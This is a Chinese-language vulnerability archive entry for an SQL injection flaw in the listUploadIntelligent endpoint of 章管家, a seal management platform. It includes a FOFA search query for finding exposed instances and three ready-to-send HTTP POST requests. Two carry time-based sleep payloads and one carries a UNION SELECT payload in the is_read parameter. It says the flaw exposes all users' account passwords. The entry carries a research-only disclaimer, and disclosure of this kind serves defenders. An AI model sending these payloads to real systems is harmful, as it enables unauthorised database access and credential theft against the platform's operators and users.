---
title: 章管家listUploadIntelligent接口存在sql注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 章管家
published: '2024-08-13'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7936.html
biupoc_url: https://poc.biu.life/ti/CWCD20WlB1zXbHnWj9NcxKmSvRtLZysDJpg9VKKOYYKFlS69_pvfDAHhfDwQYYOc01MucR-UA2QmX4Y1rGWUY6g0ZJqNNZ__jHaMhsPCEwOuY2MU
references: []
---

# 章管家listUploadIntelligent接口存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CWCD20WlB1zXbHnWj9NcxKmSvRtLZysDJpg9VKKOYYKFlS69_pvfDAHhfDwQYYOc01MucR-UA2QmX4Y1rGWUY6g0ZJqNNZ__jHaMhsPCEwOuY2MU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：章管家
- **收录日期**：2024-08-13
- **PoC 状态**：Public

## 描述

章管家是上海建业信息科技股份有限公司研发的国内专业智能印章管理平台，专注为传统印章管理提供整套解决方案。章管家存在sql注入漏洞，攻击者可以获取数据权限。

## PoC

```http
# 章管家listUploadIntelligent接口存在sql注入漏洞



listUploadIntelligent接口存在 SQL 注入漏洞。攻击者可以通过构造特定的 POST 请求注入恶意 SQL 代码，利用该漏洞对数据库执行任意 SQL 操作，获取所有用户的账户密码信息。



## fofa



```java

app="章管家-印章智慧管理平台"

```



## poc



```java

POST /app/message/listUploadIntelligent.htm?&person_id=1&unit_id=1 HTTP/1.1

Host:127.0.0.1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0

Accept: application/json, text/javascript, */*; q=0.01

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Accept-Encoding: gzip, deflate

X-Requested-With: XMLHttpRequest

Connection: close

Content-Type: application/x-www-form-urlencoded

Content-Length: 119



pageNo=1&pageSize=20&keyWord=&startDate=&endDate=&deptIds=&type_id=&is_read=-1 and (select*from(select%0Asleep(10))x)

```



```java

POST /app/message/listUploadIntelligent.htm?token=dingtalk_token&person_id=1&unit_id=1 HTTP/1.1

Host:127.0.0.1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0

Accept: application/json, text/javascript, */*; q=0.01

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Accept-Encoding: gzip, deflate

X-Requested-With: XMLHttpRequest

Connection: close

Content-Type: application/x-www-form-urlencoded

Content-Length: 119



pageNo=1&pageSize=20&keyWord=&startDate=&endDate=&deptIds=&type_id=&is_read=-1 and (select*from(select%0Asleep(10))x)

```



```java

POST /app/message/listUploadIntelligent.htm?token=dingtalk_token&person_id=1&unit_id=1 HTTP/1.1

Host:127.0.0.1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0

Accept: application/json, text/javascript, */*; q=0.01

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Accept-Encoding: gzip, deflate

X-Requested-With: XMLHttpRequest

Connection: close

Cookie: 

Content-Type: application/x-www-form-urlencoded

Content-Length: 131



pageNo=1&pageSize=20&keyWord=&startDate=&endDate=&deptIds=&type_id=&is_read=-1 union select md5(123456),2,3,4,5,6,7,8,9,10,11,12 --

```



![图片.png](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202408121121661.png)







## 漏洞来源



- https://forum.butian.net/article/528
```

独立文件：[`pocs/2024/2024_章管家listuploadintelligent接口存在sql注入漏洞.http`](../../pocs/2024/2024_章管家listuploadintelligent接口存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-7936.html
- 无
